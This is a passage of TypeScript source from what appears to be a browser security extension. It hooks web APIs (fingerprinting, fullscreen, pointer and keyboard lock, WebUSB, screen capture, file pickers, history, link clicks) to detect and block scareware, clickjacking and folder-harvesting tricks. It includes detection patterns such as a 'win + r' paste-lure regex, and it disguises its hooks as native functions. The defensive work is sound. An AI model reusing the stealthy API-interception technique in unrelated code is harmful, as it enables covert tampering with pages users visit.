  if (navGpu && typeof navGpu.requestAdapter === 'function') {
    const origReqAdapter = navGpu.requestAdapter.bind(navGpu);
    try {
      navGpu.requestAdapter = cloakAsNative(function (...args: unknown[]): Promise<unknown> {
        wasmOrWebGpuUsed = true;
        if (!evaluateAndEnforceComputeGuard()) {
          return Promise.reject(new DOMException('Blocked by Basalt Compute Isolation Guard', 'SecurityError'));
        }
        return origReqAdapter(...args);
      }, 'requestAdapter');
    } catch {
      // Ignore
    }
  }

  // =========================================================================
  // 3. Passive Hardware Fingerprinting Burst Sensor (Top Frame Only)
  // =========================================================================
  if (window === window.top) {
    const fpHits = new Set<string>();
    let fpWindowStart = 0;
    let fpReported = false;

    function recordFpHit(category: string): void {
      if (fpReported || !cfg.enabled || cfg.trustedSite) return;
      const now = SafeDateNow();
      if (now - fpWindowStart > 2500) {
        fpHits.clear();
        fpWindowStart = now;
      }
      fpHits.add(category);
      if (fpHits.size >= 2) {
        fpReported = true;
        emitSignal({
          type: 'FINGERPRINT_BURST',
          score: 20,
          severity: 'low',
          title: pick(cfg.locale, '背景記錄：硬體指紋偵察行為', 'Logged: Hardware fingerprinting reconnaissance'),
          summary: pick(
            cfg.locale,
            '此頁面短時間內讀取多項裝置硬體指紋（Canvas/WebGL/Audio），已納入靜默行為關聯。',
            'Page queried multiple device hardware fingerprint surfaces (Canvas/WebGL/Audio) in rapid succession.'
          ),
          technicalDetail: `Fingerprinting APIs called: ${Array.from(fpHits).join(', ')}`,
          actionTaken: 'recorded',
          silentUi: true
        });
      }
    }

    const origToDataURL = HTMLCanvasElement.prototype.toDataURL;
    HTMLCanvasElement.prototype.toDataURL = cloakAsNative(function (
      this: HTMLCanvasElement,
      ...args: Parameters<typeof origToDataURL>
    ): string {
      let isVisibleCreativeCanvas = false;
      try {
        if (this.isConnected) {
          const rect = this.getBoundingClientRect();
          const st = window.getComputedStyle(this);
          isVisibleCreativeCanvas =
            rect.width >= 320 &&
            rect.height >= 200 &&
            st.display !== 'none' &&
            st.visibility !== 'hidden' &&
            parseFloat(st.opacity || '1') > 0.1;
        }
      } catch {
        // Ignore in minimal VM environments
      }
      if (!isVisibleCreativeCanvas) {
        recordFpHit('canvas');
      }
      return origToDataURL.apply(this, args);
    }, 'toDataURL');

    if (typeof WebGLRenderingContext !== 'undefined') {
      const origGetParam = WebGLRenderingContext.prototype.getParameter;
      WebGLRenderingContext.prototype.getParameter = cloakAsNative(function (
        this: WebGLRenderingContext,
        pname: GLenum
      ): unknown {
        if (pname === 37445 || pname === 37446) recordFpHit('webgl');
        return origGetParam.call(this, pname);
      }, 'getParameter');
    }

    if (typeof OfflineAudioContext !== 'undefined') {
      const origStartRendering = OfflineAudioContext.prototype.startRendering;
      OfflineAudioContext.prototype.startRendering = cloakAsNative(function (
        this: OfflineAudioContext
      ): Promise<AudioBuffer> {
        recordFpHit('audio');
        return origStartRendering.call(this);
      }, 'startRendering');
    }
  }

  // =========================================================================
  // 4. Runtime Browser Control, Hostage-Lock & Hardware Peripheral Guards
  // =========================================================================
  function hasGenuineVisibleVideo(container: Element): boolean {
    if (container.tagName?.toUpperCase() === 'VIDEO') {
      const r = container.getBoundingClientRect();
      const s = window.getComputedStyle(container);
      return r.width >= 120 && r.height >= 80 && s.display !== 'none' && s.visibility !== 'hidden' && parseFloat(s.opacity || '1') > 0.15;
    }
    const videos = container.querySelectorAll?.('video');
    if (!videos || videos.length === 0) return false;
    for (let i = 0; i < videos.length; i++) {
      const v = videos[i];
      const r = v.getBoundingClientRect();
      const s = window.getComputedStyle(v);
      // Reject 1x1 / invisible dummy `<video>` elements planted inside fake BSOD/update modals!
      if (r.width >= 160 && r.height >= 100 && s.display !== 'none' && s.visibility !== 'hidden' && parseFloat(s.opacity || '1') > 0.15) {
        return true;
      }
    }
    return false;
  }

  function hasGenuineVisibleCanvas(container: Element): boolean {
    if (container.tagName?.toUpperCase() === 'CANVAS') {
      const r = container.getBoundingClientRect();
      const s = window.getComputedStyle(container);
      return r.width >= 120 && r.height >= 80 && s.display !== 'none' && s.visibility !== 'hidden' && parseFloat(s.opacity || '1') > 0.15;
    }
    const canvases = container.querySelectorAll?.('canvas');
    if (!canvases || canvases.length === 0) return false;
    for (let i = 0; i < canvases.length; i++) {
      const c = canvases[i];
      const r = c.getBoundingClientRect();
      const s = window.getComputedStyle(c);
      if (r.width >= 160 && r.height >= 100 && s.display !== 'none' && s.visibility !== 'hidden' && parseFloat(s.opacity || '1') > 0.15) {
        return true;
      }
    }
    return false;
  }

  const origRequestFullscreen = Element.prototype.requestFullscreen;
  if (origRequestFullscreen) {
    Element.prototype.requestFullscreen = cloakAsNative(function (
      this: Element,
      options?: FullscreenOptions
    ): Promise<void> {
      if (isActive('overlayHijack')) {
        const isMediaOrInteractive = hasGenuineVisibleVideo(this) || hasGenuineVisibleCanvas(this);
        if (!isMediaOrInteractive) {
          const text = ((this as HTMLElement).textContent || '').slice(0, 1500);
          const overlayRes = analyzeOverlay(
            {
              text,
              coversViewportRatio: 1,
              zIndex: 999999,
              hasDownloadAction: Boolean(this.querySelector?.('a[download], button')),
              hasCopyAction: /copy|複製|win\s*\+\s*r/i.test(text),
              isFullscreen: true
            },
            cfg.locale
          );
          if (overlayRes.shouldBlock || hasHostageLockerPageCues(text)) {
            emitSignal({
              type: 'FULLSCREEN_HIJACK',
              score: 75,
              severity: 'high',
              title: pick(
                cfg.locale,
                '已阻斷非影音元素全螢幕劫持行為',
                'Blocked Non-Video Fullscreen Hijack'
              ),
              summary: pick(
                cfg.locale,
                '網頁試圖將非影片區塊（或夾藏微縮隱藏影片的偽裝畫面）強制切換全螢幕，已阻止切換。',
                'Website attempted to force a non-video container (or dummy hidden-video wrapper) into fullscreen to spoof an OS screen.'
              ),
              technicalDetail: `Blocked non-video requestFullscreen (${overlayRes.category})`,
              actionTaken: 'blocked'
            });
            return Promise.reject(new DOMException('Blocked by Basalt Fullscreen Guard', 'NotAllowedError'));
          }
        }
      }
      return origRequestFullscreen.call(this, options);
    }, 'requestFullscreen');
  }

  // v1.4.0 CrashFix / Browser Hostage Lock Defense (`requestPointerLock` cursor trap & `navigator.keyboard.lock` Esc hijack)
  const origReqPointerLock = Element.prototype.requestPointerLock;
  if (origReqPointerLock) {
    try {
      Element.prototype.requestPointerLock = cloakAsNative(function (
        this: Element,
        ...args: Parameters<typeof origReqPointerLock>
      ): ReturnType<typeof origReqPointerLock> {
        if (isActive('overlayHijack')) {
          const isInteractiveCanvas = hasGenuineVisibleCanvas(this) || this.tagName?.toUpperCase() === 'CANVAS';
          const hasLockerCues = hasHostageLockerPageCues(samplePageTextFast(5000));
          if (
            localTabRiskScore >= 40 ||
            (!isInteractiveCanvas && (localTabRiskScore >= 20 || hasLockerCues)) ||
            (isInteractiveCanvas && hasLockerCues)
          ) {
            emitSignal({
              type: 'UI_HOSTAGE_LOCK',
              score: 80,
              severity: 'high',
              title: pick(
                cfg.locale,
                '已阻斷網頁囚禁滑鼠游標（PointerLock 人質鎖定）',
                'Blocked Malicious Mouse Cursor Trap (PointerLock)'
              ),
              summary: pick(
                cfg.locale,
                '此頁面出現偽裝當機／誘導提示或異常訊號，並試圖隱藏並鎖死您的滑鼠游標，已立即攔截。',
                'Blocked webpage from trapping and hiding your mouse cursor on a page with deceptive crash/update cues or risk signals.'
              ),
              technicalDetail: `Blocked Element.requestPointerLock on <${this.tagName?.toLowerCase()}> (risk=${localTabRiskScore})`,
              actionTaken: 'blocked'
            });
            return Promise.reject(new DOMException('Blocked by Basalt Hostage-Lock Guard', 'SecurityError')) as ReturnType<
              typeof origReqPointerLock
            >;
          }
        }
        return origReqPointerLock.apply(this, args);
      }, 'requestPointerLock');
    } catch {
      // Ignore
    }
  }

  const navKeyboard = safeProp<{ lock?: (keys?: string[]) => Promise<void> }>(navigator, 'keyboard');
  if (navKeyboard && typeof navKeyboard.lock === 'function') {
    const origKbLock = navKeyboard.lock.bind(navKeyboard);
    try {
      navKeyboard.lock = cloakAsNative(function (keys?: string[]): Promise<void> {
        if (isActive('overlayHijack')) {
          const fsEl = document.fullscreenElement;
          const isSafeInteractiveFs =
            fsEl && (hasGenuineVisibleCanvas(fsEl) || hasGenuineVisibleVideo(fsEl));
          const hasLockerCues = hasHostageLockerPageCues(samplePageTextFast(5000));
          if (localTabRiskScore >= 25 || hasLockerCues || !isSafeInteractiveFs) {
            emitSignal({
              type: 'UI_HOSTAGE_LOCK',
              score: 80,
              severity: 'high',
              title: pick(
                cfg.locale,
                '已阻斷網頁沒收鍵盤系統按鍵（KeyboardLock 鎖死 Esc）',
                'Blocked System Escape-Key Hijack (KeyboardLock)'
              ),
              summary: pick(
                cfg.locale,
                '網頁試圖攔截 Esc 等系統跳脫按鍵以阻止退出畫面，已自動拒絕。',
                'Blocked webpage from capturing Escape/system keys to trap you inside the tab.'
              ),
              technicalDetail: `Blocked navigator.keyboard.lock (risk=${localTabRiskScore}, lockerCues=${hasLockerCues})`,
              actionTaken: 'blocked'
            });
            return Promise.reject(new DOMException('Blocked by Basalt Hostage-Lock Guard', 'SecurityError'));
          }
        }
        return origKbLock(keys);
      }, 'lock');
    } catch {
      // Ignore
    }
  }

  // v1.8.7 `window.print()` Modal Hostage Loop Guard:
  // Allows single legitimate receipt/article printing, blocks rapid print-dialog freeze loops (>= 2 calls in 4s) or scareware locker traps.
  if (typeof window.print === 'function') {
    const origPrint = window.print.bind(window);
    let recentPrintCount = 0;
    let printWindowStart = 0;
    try {
      window.print = cloakAsNative(function (): void {
        if (isActive('overlayHijack')) {
          const now = SafeDateNow();
          if (now - printWindowStart > 4000) {
            recentPrintCount = 0;
            printWindowStart = now;
          }
          recentPrintCount++;
          const lockerCues = hasHostageLockerPageCues(samplePageTextFast(5000));
          if (recentPrintCount >= 2 || lockerCues) {
            emitSignal({
              type: 'UI_HOSTAGE_LOCK',
              score: 75,
              severity: 'high',
              title: pick(
                cfg.locale,
                '已阻斷網頁透過連續列印視窗凍結分頁（Print Loop 鎖定）',
                'Blocked Repetitive Print-Dialog Tab Freeze (Hostage Loop)'
              ),
              summary: pick(
                cfg.locale,
                '網頁試圖連續彈出列印對話窗（或配合恐嚇畫面）癱瘓瀏覽器操作，已自動攔截。',
                'Blocked repetitive or scareware-triggered window.print() modal loop designed to freeze your browser tab.'
              ),
              technicalDetail: `Blocked window.print() hostage loop (count=${recentPrintCount}, locker=${lockerCues})`,
              actionTaken: 'blocked'
            });
            return;
          }
        }
        return origPrint();
      }, 'print');
    } catch {
      // Ignore
    }
  }

  // Hardware Peripheral Firmware Protection (`WebUSB`, `WebHID`, `WebSerial`, `WebBluetooth`)
  const navHw = navigator as unknown as Record<
    string,
    { requestDevice?: (...a: unknown[]) => Promise<unknown>; requestPort?: (...a: unknown[]) => Promise<unknown> } | undefined
  >;
  for (const [apiName, methodName, label] of [
    ['usb', 'requestDevice', 'WebUSB'],
    ['hid', 'requestDevice', 'WebHID'],
    ['serial', 'requestPort', 'WebSerial'],
    ['bluetooth', 'requestDevice', 'WebBluetooth']
  ] as const) {
    const apiObj = safeProp<{
      requestDevice?: (...a: unknown[]) => Promise<unknown>;
      requestPort?: (...a: unknown[]) => Promise<unknown>;
    }>(navHw, apiName);
    const fn = apiObj?.[methodName];
    if (apiObj && typeof fn === 'function') {
      const origHwFn = fn.bind(apiObj);
      try {
        apiObj[methodName] = cloakAsNative(function (...args: unknown[]): Promise<unknown> {
          if (isActive('runtimeIsolation')) {
            const coerced = hasDeceptiveHardwareText(samplePageTextFast(5000));
            const fsEl = document.fullscreenElement;
            const inSuspiciousFs = Boolean(
              fsEl && !hasGenuineVisibleCanvas(fsEl) && !hasGenuineVisibleVideo(fsEl)
            );
            if (localTabRiskScore >= 25 || coerced || inSuspiciousFs) {
              emitSignal({
                type: 'HARDWARE_PERIPHERAL_HIJACK',
                score: 85,
                severity: 'high',
                title: pick(
                  cfg.locale,
                  `已阻斷可疑頁面存取實體硬體裝置（${label} 韌體保護）`,
                  `Blocked Suspicious Physical Hardware Access (${label} Firmware Guard)`
                ),
                summary: pick(
                  cfg.locale,
                  `此頁面出現驅動／驗證誘導話術或異常行為訊號，已攔截其連線 USB / HID 硬體週邊的請求，防止鍵盤滑鼠韌體遭惡意改寫。`,
                  `Blocked ${label} peripheral access on a page exhibiting driver/verification lures or risk signals to prevent BadUSB firmware tampering.`
                ),
                technicalDetail: `Blocked navigator.${apiName}.${methodName} (risk=${localTabRiskScore}, coerced=${coerced})`,
                actionTaken: 'blocked'
              });
              return Promise.reject(new DOMException(`Blocked by Basalt ${label} Guard`, 'SecurityError'));
            }
          }
          return origHwFn(...args);
        }, methodName);
      } catch {
        // Ignore
      }
    }
  }

  if (typeof Notification !== 'undefined' && typeof Notification.requestPermission === 'function') {
    const origReqPerm = Notification.requestPermission.bind(Notification);
    try {
      Notification.requestPermission = cloakAsNative(function (
        callback?: NotificationPermissionCallback
      ): Promise<NotificationPermission> {
        if (isActive('overlayHijack')) {
          const pageText = samplePageTextFast(5000);
          if (hasDeceptiveNotificationText(pageText)) {
            emitSignal({
              type: 'DECEPTIVE_NOTIFICATION',
              score: 55,
              severity: 'medium',
              title: pick(
                cfg.locale,
                '已靜默阻斷強制誘導式推播通知請求',
                'Silently denied coerced desktop notification prompt'
              ),
              summary: pick(
                cfg.locale,
                '網頁以解鎖或驗證為由誘導授權桌面推播權限，已自動拒絕。',
                'Website attempted to coerce notification permissions under the guise of verification. Automatically denied.'
              ),
              technicalDetail: 'Silently denied coerced Notification.requestPermission()',
              actionTaken: 'blocked',
              silentUi: true
            });
            if (typeof callback === 'function') callback('denied');
            return Promise.resolve('denied');
          }
        }
        return origReqPerm(callback);
      }, 'requestPermission');
    } catch {
      // Ignore
    }
  }

  const winAny = window as unknown as Record<string, unknown>;
  if (typeof winAny.showDirectoryPicker === 'function') {
    const origDirPicker = (winAny.showDirectoryPicker as (...args: unknown[]) => Promise<unknown>).bind(window);
    try {
      winAny.showDirectoryPicker = cloakAsNative(function (...args: unknown[]): Promise<unknown> {
        if (isActive('runtimeIsolation') && localTabRiskScore >= 30) {
          emitSignal({
            type: 'FILEJACKING_BLOCK',
            score: 75,
            severity: 'high',
            title: pick(
              cfg.locale,
              '已阻斷異常頁面要求本機資料夾讀寫權限',
              'Blocked Local Directory Read/Write Request on Suspicious Page'
            ),
            summary: pick(
              cfg.locale,
              '此頁面已出現異常行為訊號，並試圖要求存取您電腦上的整個資料夾，已自動攔截。',
              'This page exhibited suspicious behaviors and attempted to request full local folder access. Request blocked.'
            ),
            technicalDetail: `Blocked window.showDirectoryPicker() on tab with risk=${localTabRiskScore}`,
            actionTaken: 'blocked'
          });
          return Promise.reject(new DOMException('Blocked by Basalt FileJacking Guard', 'SecurityError'));
        }
        return origDirPicker(...args);
      }, 'showDirectoryPicker');
    } catch {
      // Ignore
    }
  }

  // Block `showSaveFilePicker` direct-to-disk executable droppers bypassing `chrome.downloads`
  if (typeof winAny.showSaveFilePicker === 'function') {
    const origSavePicker = (winAny.showSaveFilePicker as (...args: unknown[]) => Promise<unknown>).bind(window);
    try {
      winAny.showSaveFilePicker = cloakAsNative(function (options?: unknown, ...rest: unknown[]): Promise<unknown> {
        if (isActive('downloadGate')) {
          const check = analyzeSaveFilePickerRequest(options, localTabRiskScore, cfg.locale);
          if (check.shouldBlock) {
            emitSignal({
              type: 'DIRECT_DISK_DROPPER',
              score: 85,
              severity: 'high',
              title: pick(
                cfg.locale,
                '已阻斷網頁繞過下載把關直接寫入高風險檔案',
                'Blocked Direct-to-Disk Executable Dropper (showSaveFilePicker)'
              ),
              summary: check.reason,
              technicalDetail: check.detail,
              actionTaken: 'blocked'
            });
            return Promise.reject(new DOMException('Blocked by Basalt Download Gate', 'SecurityError'));
          }
        }
        return origSavePicker(options, ...rest);
      }, 'showSaveFilePicker');
    } catch {
      // Ignore
    }
  }

  // Coerced Screen-Recording (`getDisplayMedia`) & Camera/Mic (`getUserMedia`) Hijack Guard
  const navMediaDevices = safeProp<MediaDevices>(navigator, 'mediaDevices');
  if (navMediaDevices) {
    const origGetDisplay = navMediaDevices.getDisplayMedia?.bind(navMediaDevices);
    if (origGetDisplay) {
      try {
        navMediaDevices.getDisplayMedia = cloakAsNative(function (
          constraints?: DisplayMediaStreamOptions
        ): Promise<MediaStream> {
          if (isActive('overlayHijack')) {
            const coerced = hasDeceptiveMediaCaptureText(samplePageTextFast(5000));
            const fsEl = document.fullscreenElement;
            const fullscreenTrap =
              Boolean(fsEl) && !hasGenuineVisibleVideo(fsEl!) && !hasGenuineVisibleCanvas(fsEl!);
            if (localTabRiskScore >= 40 || coerced || fullscreenTrap) {
              emitSignal({
                type: 'MEDIA_CAPTURE_HIJACK',
                score: 85,
                severity: 'high',
                title: pick(
                  cfg.locale,
                  '已阻斷異常或誘導頁面的「螢幕畫面錄製／共享」請求',
                  'Blocked Coerced or High-Risk Screen Recording Request'
                ),
                summary: pick(
                  cfg.locale,
                  '此頁面出現誘導驗證話術或異常行為訊號，已攔截其要求錄製您電腦整個螢幕畫面的請求。',
                  'Blocked a screen-sharing request on a page exhibiting deceptive verification cues or high-risk behaviors.'
                ),
                technicalDetail: `Blocked getDisplayMedia (risk=${localTabRiskScore}, coerced=${coerced}, fs=${fullscreenTrap})`,
                actionTaken: 'blocked'
              });
              return Promise.reject(new DOMException('Blocked by Basalt Media Capture Guard', 'NotAllowedError'));
            }
          }
          return origGetDisplay(constraints);
        }, 'getDisplayMedia');
      } catch {
        // Ignore
      }
    }

    const origGetUserMedia = navMediaDevices.getUserMedia?.bind(navMediaDevices);
    if (origGetUserMedia) {
      try {
        navMediaDevices.getUserMedia = cloakAsNative(function (
          constraints?: MediaStreamConstraints
        ): Promise<MediaStream> {
          if (isActive('overlayHijack')) {
            const coerced = hasDeceptiveMediaCaptureText(samplePageTextFast(5000));
            if (localTabRiskScore >= 40 || coerced) {
              emitSignal({
                type: 'MEDIA_CAPTURE_HIJACK',
                score: 80,
                severity: 'high',
                title: pick(
                  cfg.locale,
                  '已阻斷異常或誘導頁面的「視訊鏡頭／麥克風」存取請求',
                  'Blocked Coerced or High-Risk Camera / Microphone Request'
                ),
                summary: pick(
                  cfg.locale,
                  '此頁面以年齡驗證或解鎖播放為由誘導開啟鏡頭／麥克風（或已觸發高風險訊號），已自動攔截。',
                  'Blocked camera/microphone capture on a page using deceptive unlock/verification lures or triggering risk signals.'
                ),
                technicalDetail: `Blocked getUserMedia (risk=${localTabRiskScore}, coerced=${coerced})`,
                actionTaken: 'blocked'
              });
              return Promise.reject(new DOMException('Blocked by Basalt Media Capture Guard', 'NotAllowedError'));
            }
          }
          return origGetUserMedia(constraints);
        }, 'getUserMedia');
      } catch {
        // Ignore
      }
    }
  }

  const navServiceWorker = safeProp<ServiceWorkerContainer>(navigator, 'serviceWorker');
  if (navServiceWorker && typeof navServiceWorker.register === 'function') {
    const origSwRegister = navServiceWorker.register.bind(navServiceWorker);
    try {
      navServiceWorker.register = cloakAsNative(function (
        scriptURL: string | URL,
        options?: RegistrationOptions
      ): Promise<ServiceWorkerRegistration> {
        if (isActive('runtimeIsolation') && localTabRiskScore >= 50) {
          emitSignal({
            type: 'ROGUE_SERVICE_WORKER',
            score: 65,
            severity: 'high',
            title: pick(
              cfg.locale,
              '已靜默阻止高風險頁面註冊背景常駐程式',
              'Silently blocked high-risk page from registering persistent Service Worker'
            ),
            summary: pick(
              cfg.locale,
              '此頁面已觸發高風險行為，已阻止其註冊持久化 Service Worker。',
              'Page triggered high-risk indicators and was prevented from registering a persistent Service Worker.'
            ),
            technicalDetail: `Blocked serviceWorker.register(${String(scriptURL)}) at risk=${localTabRiskScore}`,
            actionTaken: 'blocked',
            silentUi: true
          });
          return Promise.reject(new DOMException('Blocked by Basalt ServiceWorker Guard', 'SecurityError'));
        }
        return origSwRegister(scriptURL, options);
      }, 'register');
    } catch {
      // Ignore
    }
  }

  let historyCallsInWindow = 0;
  let historyWindowStart = 0;
  let historyStuffingReported = false;
  const resetHistoryBurstOnTrustedGesture = (ev: Event): void => {
    if (ev.isTrusted) {
      historyCallsInWindow = 0;
      historyWindowStart = SafeDateNow();
    }
  };
  window.addEventListener('pointerdown', resetHistoryBurstOnTrustedGesture, true);
  window.addEventListener('keydown', resetHistoryBurstOnTrustedGesture, true);

  function allowHistoryMutation(): boolean {
    if (!isActive('runtimeIsolation')) return true;
    const now = SafeDateNow();
    if (now - historyWindowStart > 1000) {
      historyCallsInWindow = 0;
      historyWindowStart = now;
    }
    historyCallsInWindow++;
    if (historyCallsInWindow > 25) {
      if (!historyStuffingReported) {
        historyStuffingReported = true;
        emitSignal({
          type: 'HISTORY_STUFFING',
          score: 35,
          severity: 'low',
          title: pick(cfg.locale, '已靜默攔截網頁綁架「上一頁」返回鍵', 'Silently blocked Back-Button history stuffing'),
          summary: pick(
            cfg.locale,
            '網頁短時間內連續塞入大量瀏覽紀錄試圖鎖死返回鍵，已自動攔截多餘紀錄。',
            'Website flooded history.pushState entries to trap your Back button. Excess entries were dropped.'
          ),
          technicalDetail: 'Capped excessive un-interacted history.pushState burst (>25/sec)',
          actionTaken: 'blocked',
          silentUi: true
        });
      }
      return false;
    }
    return true;
  }

  try {
    const origPushState = history.pushState.bind(history);
    history.pushState = cloakAsNative(function (...args: Parameters<typeof origPushState>): void {
      if (!allowHistoryMutation()) return;
      return origPushState(...args);
    }, 'pushState');

    // `history.replaceState` mutates the current entry in-place without adding Back-Button entries
    // (used at 30-60fps by map panning, scroll-position restoration, and media scrubbers).
    const origReplaceState = history.replaceState.bind(history);
    history.replaceState = cloakAsNative(function (...args: Parameters<typeof origReplaceState>): void {
      return origReplaceState(...args);
    }, 'replaceState');
  } catch {
    // Ignore in restricted/sandboxed contexts
  }

  let lastClickTarget: Element | null = null;
  let lastClickAt = 0;
  let lastClickWasTrusted = false;
  let lastClickedCrossSiteAnchor = false;
  let recentWindowOpenCount = 0;
  let windowOpenResetAt = 0;
  const anchorInitialHref = new WeakMap<HTMLAnchorElement, { href: string; hadBlankTarget: boolean }>();

  function resolveUrlSafe(raw: string): string {
    if (!raw) return '';
    try {
      return new SafeURL(raw, document.baseURI || location.href).href;
    } catch {
      return '';
    }
  }

  function snapshotAnchor(el: Element | null): void {
    const a = el?.closest?.('a[href]') as HTMLAnchorElement | null;
    if (!a || anchorInitialHref.has(a)) return;
    const resolved = resolveUrlSafe(a.getAttribute('href') || a.href || '');
    if (resolved.startsWith('http://') || resolved.startsWith('https://')) {
      anchorInitialHref.set(a, {
        href: resolved,
        hadBlankTarget: (a.getAttribute('target') || '').toLowerCase() === '_blank'
      });
    }
  }

  window.addEventListener('pointerover', (ev) => {
    if (ev.target instanceof Element) snapshotAnchor(ev.target);
  }, true);

  window.addEventListener('focusin', (ev) => {
    if (ev.target instanceof Element) snapshotAnchor(ev.target);
  }, true);

  function rectOverlapsVisibleVideo(rect: DOMRect): boolean {
    const videos = document.querySelectorAll?.('video');
    if (!videos || videos.length === 0) return false;
    for (let i = 0; i < Math.min(videos.length, 16); i++) {
      const vr = videos[i].getBoundingClientRect();
      if (vr.width < 120 || vr.height < 80) continue;
      const ix = Math.max(0, Math.min(rect.right, vr.right) - Math.max(rect.left, vr.left));
      const iy = Math.max(0, Math.min(rect.bottom, vr.bottom) - Math.max(rect.top, vr.top));
      if (ix * iy >= vr.width * vr.height * 0.25) {
        return true;
      }
    }
    return false;
  }

  function isTransparentGlassAnchor(anchor: HTMLAnchorElement): boolean {
    const style = window.getComputedStyle(anchor);
    if (style.position !== 'fixed' && style.position !== 'absolute') return false;
    const rect = anchor.getBoundingClientRect();
    if (rect.width < 140 || rect.height < 100) return false;

    const vw = Math.max(window.innerWidth || 1, 1);
    const vh = Math.max(window.innerHeight || 1, 1);
    const visW = Math.max(0, Math.min(vw, rect.right) - Math.max(0, rect.left));
    const visH = Math.max(0, Math.min(vh, rect.bottom) - Math.max(0, rect.top));
    const viewportRatio = (visW * visH) / (vw * vh);
    // Preserve standard Tailwind / Bootstrap `.stretched-link` / social link-preview cards (`position: absolute; inset: 0`)
    // that neither blanket >= 35% of the viewport nor sit on top of a `<video>` player!
    if (viewportRatio < 0.35 && !rectOverlapsVisibleVideo(rect)) {
      return false;
    }

    const opacity = parseFloat(style.opacity || '1');
    if (opacity <= 0.1) return true;
    const hasText = (anchor.textContent || '').trim().length > 0;
    if (hasText) return false;
    const hasVisualChild = Boolean(anchor.querySelector('img, svg, picture, canvas, video'));
    if (hasVisualChild) return false;
    return !style.backgroundImage || style.backgroundImage === 'none';
  }

  window.addEventListener('click', (ev) => {
    const target = ev.target instanceof Element ? ev.target : null;
    lastClickTarget = target;
    lastClickAt = SafeDateNow();
    lastClickWasTrusted = Boolean(ev.isTrusted);
    lastClickedCrossSiteAnchor = false;

    // v1.4.0 / v1.8.2 Hidden / Transparent `<input type="file" webkitdirectory>` Directory Harvesting Guard
    // Distinguishes legitimate custom-styled "Upload Folder" controls (Google Drive / Dropbox / GitHub / Ant Design)
    // from FileJacking clickjacking overlays stretched across the viewport or over deceptive "Play Video / Verify" buttons!
    if (
      target instanceof HTMLInputElement &&
      target.type === 'file' &&
      (target.hasAttribute('webkitdirectory') || Boolean((target as unknown as { webkitdirectory?: boolean }).webkitdirectory)) &&
      isActive('runtimeIsolation')
    ) {
      const style = window.getComputedStyle(target);
      const rect = target.getBoundingClientRect();
      const vw = Math.max(window.innerWidth || 1, 1);
      const vh = Math.max(window.innerHeight || 1, 1);
      const areaRatio = (Math.max(0, rect.width) * Math.max(0, rect.height)) / (vw * vh);
      const isTransparentPositioned =
        (style.position === 'fixed' || style.position === 'absolute') &&
        parseFloat(style.opacity || '1') <= 0.1 &&
        rect.width >= 80 &&
        rect.height >= 40;

      let hasExplicitFolderUploadUi = false;
      if (isTransparentPositioned && areaRatio < 0.25) {
        const container =
          target.closest('label, button, [role="button"]') || target.parentElement;
        const containerText = `${target.getAttribute('aria-label') || ''} ${target.title || ''} ${(container?.textContent || '').slice(0, 160)}`;
        const hasUploadWords =
          /(\b(?:upload|folder|directory|files?|browse|import|drop|choose)\b|上傳|資料夾|目錄|選擇檔案|匯入|拖曳)/i.test(
            containerText
          );
        const hasDeceptiveLureWords =
          /(\b(?:play|video|movie|verify|human|robot|captcha|unlock|game)\b|18\+|播放|影片|觀看|驗證|機器人|解鎖|遊戲)/i.test(
            containerText
          );
        hasExplicitFolderUploadUi = hasUploadWords && !hasDeceptiveLureWords;
      }

      const isTransparentOverlayTrap = isTransparentPositioned && !hasExplicitFolderUploadUi;
      if (isTransparentOverlayTrap || localTabRiskScore >= 30) {
        ev.preventDefault();
        ev.stopImmediatePropagation();
        emitSignal({
          type: 'FILEJACKING_BLOCK',
          score: 85,
          severity: 'high',
          title: pick(
            cfg.locale,
            '已阻斷透明偽裝層誘導上傳整包本機資料夾（webkitdirectory）',
            'Blocked Transparent Directory-Upload Clickjacking Trap (webkitdirectory)'
          ),
          summary: pick(
            cfg.locale,
            '網頁利用透明隱藏的資料夾選擇器覆蓋於頁面上（或已觸發異常訊號），試圖一次性讀取整個本機資料夾，已立即攔截。',
            'Blocked a transparent overlaid <input webkitdirectory> trap attempting to harvest an entire local folder.'
          ),
          technicalDetail: `Blocked <input type="file" webkitdirectory> trap (overlay=${isTransparentOverlayTrap}, risk=${localTabRiskScore})`,
          actionTaken: 'blocked'
        });
        return;
      }
    }

    const anchor = (target?.closest('a[href]') as HTMLAnchorElement | null) || null;
    if (!anchor) return;

    // Strip covert `<a ping="...">` Hyperlink Auditing POST beacons if they violate localhost or skimmer boundaries!
    const rawPing = anchor.getAttribute('ping');
    if (rawPing && !checkPingListAllowed(rawPing)) {
      anchor.removeAttribute('ping');
    }

    const rawHref = anchor.getAttribute('href') || anchor.href || '';

    // 1. Dangerous OS URI Protocol Guard
    if (isActive('runtimeIsolation')) {
      const badScheme = detectDangerousProtocol(rawHref);
      if (badScheme) {
        ev.preventDefault();
        ev.stopImmediatePropagation();
        emitSignal({
          type: 'DANGEROUS_PROTOCOL',
          score: 85,
          severity: 'high',
          title: pick(
            cfg.locale,
            `已阻斷高風險系統通訊協定喚醒（${badScheme}:）`,
            `Blocked High-Risk OS Protocol Invocation (${badScheme}:)`
          ),
          summary: pick(
            cfg.locale,
            '網頁試圖喚醒本機系統搜尋或安裝協定，已立即攔截。',
            'Website attempted to invoke a local OS search or installer URI protocol and was blocked.'
          ),
          technicalDetail: `Blocked dangerous URI scheme click: ${rawHref.slice(0, 100)}`,
          actionTaken: 'blocked'
        });
        return;
      }
    }

    const currentAbsHref = resolveUrlSafe(rawHref);
    const isHttp = currentAbsHref.startsWith('http://') || currentAbsHref.startsWith('https://');
    if (!isHttp) return;

    // 2. Last-millisecond Href-Swap / Tab-Under Link Mutation Guard:
    //    User hovered a same-site video link (/watch/2), script mutated a.href to cross-site ad URL on mousedown/click
    const snap = anchorInitialHref.get(anchor);
    if (
      isActive('runtimeIsolation') &&
      snap &&
      isSameSite(location.href, snap.href) &&
      !isSameSite(location.href, currentAbsHref)
    ) {
      anchor.href = snap.href;
      if (!snap.hadBlankTarget && anchor.getAttribute('target') === '_blank') {
        anchor.removeAttribute('target');
      }
      emitSignal({
        type: 'POPUNDER_HIJACK',
        score: 45,
        severity: 'medium',
        title: pick(cfg.locale, '已靜默還原遭點擊瞬間偷換的連結網址', 'Silently restored click-time hijacked link URL'),
        summary: pick(
          cfg.locale,
          '網頁在您點擊站內連結瞬間試圖將目標偷換為外部網站，已自動還原為原本頁面。',
          'Website mutated a same-site link to an external URL on click. Restored original destination.'
        ),
        technicalDetail: `Restored mutated anchor href back to same-site destination`,
        actionTaken: 'blocked',
        silentUi: true
      });
      return;
    }

    const isCrossSiteLink = !isSameSite(location.href, currentAbsHref);

